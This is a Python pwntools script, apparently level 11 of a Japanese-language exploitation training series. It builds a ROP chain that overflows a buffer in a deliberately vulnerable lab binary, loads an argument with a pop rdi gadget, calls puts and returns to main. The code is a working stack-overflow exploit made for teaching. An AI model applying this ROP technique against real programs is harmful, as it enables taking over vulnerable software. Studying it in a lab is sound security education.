# -*- coding: utf-8 -*-
"""ROP チェーンで引数を積んでから libc の関数を呼ぶ（Lv11）。

題材は `hello_vuln_nx`（No PIE / NX）。Lv10（ret2libc で `system`）との違いは、
**関数を呼ぶ前に引数をレジスタへ積む**こと。ここでは `puts(msg)` を呼んで、
チェーンが「値の積み込み → 呼び出し → 戻って main へ」で動くことを見る。

チェーン: `pop rdi` → `gadget_msg_lv11` → `puts@plt` → `main`。
"""
from pwn import ELF, flat, p64

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

MARKER = stage_marker(11).encode()
BIN = "hello_vuln_nx"
OFFSET = 264


def run() -> bool:
    elf = ELF(binary(BIN), checksec=False)
    pop_rdi = elf.symbols["gadget_pop_rdi"]
    msg = elf.symbols["gadget_msg_lv11"]
    puts_plt = elf.plt["puts"]
    main = elf.symbols["main"]
    log.info(f"pop rdi={pop_rdi:#x} msg={msg:#x} puts@plt={puts_plt:#x} main={main:#x}")

    payload = flat_arch(b"A" * OFFSET, p64(pop_rdi), p64(msg), p64(puts_plt), p64(main))
    for attempt in range(1, 4):
        io = spawn(BIN, no_aslr=False)
        io.sendline(payload)
        io.shutdown("send")
        out = io.recvall(timeout=8)
        rc = io.poll()
        io.close()
        if MARKER in out:
            log.success(f"引数を積んで puts を呼び、main へ戻れた（{attempt} 回目）")
            print(MARKER.decode())
            return True
        log.info(f"{attempt} 回目: rc={rc}")
    log.failure("チェーンが通らなかった")
    return False
